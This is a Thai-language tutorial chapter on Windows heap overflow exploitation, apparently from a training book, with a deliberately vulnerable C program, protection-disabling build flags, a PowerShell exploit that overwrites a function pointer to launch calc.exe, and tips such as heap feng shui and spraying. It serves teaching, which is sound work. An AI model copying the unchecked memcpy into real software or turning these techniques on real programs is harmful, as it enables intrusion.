---
title: Heap Overflow
order: 20
draft: true
description: overflow บน Heap ไม่มี Return Address ให้ทับ แล้วเราจะทับอะไรดี ?
cover: /images/pwnbook/windows/heap-based/heap-overflow/cover.png
downloads:
  - name: win-heap-overflow.zip
    url: /downloads/pwnbook/windows/win-heap-overflow.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

บทที่แล้วเรารู้จักหน้าตาของ Heap บน Windows กันไปแล้ว บทนี้มาลงมือกันจริง ๆ ครับ เริ่มจากช่องโหว่ที่คุ้นเคยที่สุดก่อนเลย **Buffer Overflow** แต่รอบนี้ buffer ของเราอยู่บน **Heap**

บน Stack เรา overflow ไปทับ `Return Address` ใช่ไหมครับ แต่บน Heap ไม่มี `Return Address` ให้ทับ

> 🤔 แล้วเราจะทับอะไร ?

คำตอบคือ **chunk ที่อยู่ถัดไป** ครับ ถ้าในนั้นมีของสำคัญอย่าง function pointer อยู่ เราก็คุมโปรแกรมได้เหมือนกัน

----
# โจทย์

```c {7-10,34-36,39,40}
// hof.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

typedef struct {
    void (*say)(char *name);
    char prefix[0x400];
} Greeter;

void hello(char *name) { printf("hello %s\n", name); }

void win(char *name) {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

int main(int argc, char **argv) {
    FILE *f;
    char *data, *name;
    Greeter *g;
    size_t size;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !(f = fopen(argv[1], "rb"))) {
        puts("usage: hof.exe <file>");
        return 1;
    }
    data = malloc(0x1000);
    size = fread(data, 1, 0x1000, f);

    name = malloc(0x400);               // [1] chunk ของเรา
    g = malloc(sizeof(Greeter));        // [2] chunk ที่มี function pointer
    g->say = hello;
    printf("name = %p\ng    = %p\n", name, g);

    memcpy(name, data, size);           // [3] Heap Overflow
    g->say(name);                       // [4] เรียกผ่าน function pointer

    free(g);
    free(name);
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi hof.c /Fe:hof.exe /link /DYNAMICBASE:NO /FIXED /DEBUG
```

โปรแกรมขอ memory 2 ก้อนครับ

- `[1]` `name` ขนาด `0x400` เอาไว้เก็บชื่อจากไฟล์ของเรา
- `[2]` `g` เป็น struct `Greeter` ที่มี **function pointer** ชื่อ `say` อยู่ตัวแรกสุด (ชี้ไปที่ `hello`)

แล้ว `[3]` ก็ `memcpy` ข้อมูลของเราลง `name` โดยไม่เช็คขนาด ก่อนที่ `[4]` จะเรียก `g->say(name)`

ลองรันกับไฟล์ที่มีแค่คำว่า `Nate` ดูก่อนครับ

```text title="PowerShell"
PS C:\pwn> .\hof.exe hof_ok.bin
name = 000000000048F680
g    = 000000000048FA90
hello Nate
```

`0x48FA90 - 0x48F680 = 0x410` ครับ `g` อยู่ **ถัดจาก `name` พอดี** ห่างกันแค่ `0x400` ของ `name` บวก header อีก `0x10`

> [!NOTE] ทำไมถึงอยู่ติดกัน ?
> จำ `Back-End` จากบท [Introduction to Windows Heap Exploitation](/pwnbook/windows/heap-based/introduction-to-windows-heap-exploitation/) ได้ไหมครับ ถ้าขนาดนั้นยังไม่ถูกขอบ่อยจน `LFH` เปิด chunk จะถูกหั่นออกมาจากก้อนใหญ่เรียงต่อกันไปเรื่อย ๆ \
> ผมรันดู 8 รอบ address เปลี่ยนทุกรอบ แต่ระยะห่างเป็น `0x410` ทุกรอบครับ

# Heap ตอนนี้หน้าตาเป็นยังไง

```stack title="Heap ก่อน overflow"
* 0x400 bytes | name | ข้อมูลของเรา `memcpy` เขียนจากตรงนี้
! 0x408 bytes | g | 8 bytes แรกคือ `g->say` ที่ชี้ไป hello
```

```stack title="ดูใกล้ ๆ ตรงรอยต่อ"
* name | ข้อมูลของเรา (0x400 bytes) | `memcpy` เขียนจากตรงนี้
! name + 0x400 | header ของ chunk ถัดไป (0x10 bytes) | `_HEAP_ENTRY` ที่ถูกเข้ารหัส
! g = name + 0x410 | g->say → hello | เป้าหมาย
g + 0x8 | g->prefix
```

ระหว่างเรากับเป้าหมายมี header `_HEAP_ENTRY` ของ chunk `g` ขวางอยู่ 16 bytes ครับ

และ อย่างที่คุยกันในบทที่แล้ว header นี้ **ถูกเข้ารหัส** ไว้ เราไม่รู้ว่าต้องเขียนค่าอะไรลงไปมันถึงจะยังถูกต้อง

> "แล้วถ้าเขียนทับมั่ว ๆ ไปเลยล่ะ ?"

ลองดูครับ ผมส่ง `A` ไป `0x400` ตัว ตามด้วย `B` อีก 16 ตัวให้ทับ header พอดี โดยยังไม่แตะ `g->say`

```text title="PowerShell"
PS C:\pwn> .\hof.exe hof_hdr.bin
name = 00000000004CF270
g    = 00000000004CF680
hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA...
PS C:\pwn> "exit code = 0x{0:x}" -f $LASTEXITCODE
exit code = 0xc0000374
```

โปรแกรมยัง print `hello` ได้ตามปกติครับ แต่จบด้วย `0xC0000374` (`STATUS_HEAP_CORRUPTION`)

เพราะว่า Windows **ไม่ได้เช็ค header ตลอดเวลา** มันเช็คแค่ตอนที่ chunk นั้นถูกหยิบมาใช้งาน ซึ่งในโจทย์นี้ก็คือตอน `free(g)` ท้ายโปรแกรม

> [!TIP] 💡 นี่แหละช่องว่างของเรา
> ระหว่าง "header พัง" กับ "Windows มาเจอ" มีช่วงเวลาอยู่ครับ ถ้าโปรแกรม **ใช้ของที่เราเขียนทับก่อน** ที่จะมีใครไปแตะ chunk นั้น เราก็ได้คุมโปรแกรมไปก่อนแล้ว header จะพังก็ช่างมัน \
> ในโจทย์นี้ `g->say(name)` ที่ `[4]` ถูกเรียกก่อน `free(g)` พอดีเลย ^^

# Exploit

```powershell title="exploit.ps1"
function p64([Int64]$v) { [BitConverter]::GetBytes($v) }

$payload  = [byte[]](,0x41 * 0x400)     # name เต็ม chunk
$payload += [byte[]](,0x42 * 0x10)      # header ของ chunk ถัดไป (พังแน่นอน)
$payload += p64 0x140001030             # g->say = win

[IO.File]::WriteAllBytes("C:\pwn\hof.bin", [byte[]]$payload)
C:\pwn\hof.exe C:\pwn\hof.bin
```

```payload title="hof.bin"
mark: 0x400 = จบ chunk name
mark: 0x410 = g->say
"A" * 0x400 | เต็ม chunk `name` #dim
"B" * 0x10 | header ของ `g` (พัง) #gold
p64(0x140001030) | `g->say` = `win` #red
```

มาดูใน `WinDbg` กันครับ ผมหยุดไว้ที่บรรทัด `memcpy` แล้วดู memory ตั้งแต่ header ของ `g` (`g-0x10`) ก่อนและหลัง

![heap](/images/pwnbook/windows/heap-based/heap-overflow/hof-heap.png "ก่อน และ หลัง `memcpy`")

**ก่อน** → header หน้าตามั่ว ๆ (`0800621c8a744ff0`) เพราะถูกเข้ารหัสอยู่ และ `g->say` ชี้ไปที่ `hof!hello`

**หลัง** → header กลายเป็น `42424242...` ของเราหมดแล้ว และ `g->say` ชี้ไปที่ **`hof!win`**

> [!WARNING]
> ถ้าจะเปิดโจทย์ Heap ใน `WinDbg` อย่าลืมใส่ `-hd` นะครับ (`windbg -hd hof.exe hof.bin`) ไม่งั้น `Debug Heap` จะทำให้ระยะห่างระหว่าง chunk ไม่เหมือนตอนรันจริง แล้ว offset `0x410` ของเราจะผิด

![calc](/images/pwnbook/windows/heap-based/heap-overflow/hof-calc.png "ทับแค่ header โดนจับ แต่ถ้าทับ function pointer ด้วยก็ชนะ")

`you win!` และ `calc.exe` เด้งขึ้นมาครับ ^^

> [!NOTE]
> ถ้าดู exit code หลังจาก `calc.exe` เด้งแล้ว บางรอบจะเห็นเป็น `0xC0000374` ครับ เพราะตอนที่ `win()` กำลังปิดโปรแกรม Windows ไปแตะ Heap แล้วเจอ header ที่พังพอดี แต่ตอนนั้นเราได้สิ่งที่ต้องการไปแล้ว 555 \
> ถ้าเป็น exploit จริง ๆ ที่อยากให้โปรแกรมรันต่อได้ ก็ต้องซ่อม header กลับให้ถูก ซึ่งต้อง leak ค่าที่ใช้เข้ารหัสออกมาก่อน

# ในโลกจริง

โจทย์นี้ใจดีมากครับ เพราะ chunk ของเรากับเป้าหมายถูกขอติดกัน และ เป้าหมายถูกใช้ทันที ของจริงเราต้องทำให้เกิดสถานการณ์แบบนี้ขึ้นมาเอง

| ต้องทำอะไร | ยังไง |
|:---|:---|
| ให้เป้าหมายมาอยู่ถัดจาก buffer ของเรา | จัดลำดับการ `malloc` / `free` ของโปรแกรม (เรียกว่า `Heap Feng Shui`) |
| รู้ว่าขนาดนั้นอยู่ฝั่ง `Back-End` หรือ `LFH` | ถ้าเป็น `LFH` ตำแหน่งจะถูกสุ่ม ต้องใช้วิธี spray ให้เป้าหมายเต็มไปหมดแทน |
| หาของน่าทับ | function pointer, `vtable` ของ object ใน C++, ขนาดของ buffer หรือ pointer ที่จะถูกเขียนลงไปทีหลัง |
| ให้มันถูกใช้ก่อนโดนจับ | เลือกเป้าหมายที่ถูกใช้ก่อนจะมีการ `free` หรือ `malloc` มาโดน chunk ที่พัง |

ไฟล์ทั้งหมดอยู่ใน `win-heap-overflow.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
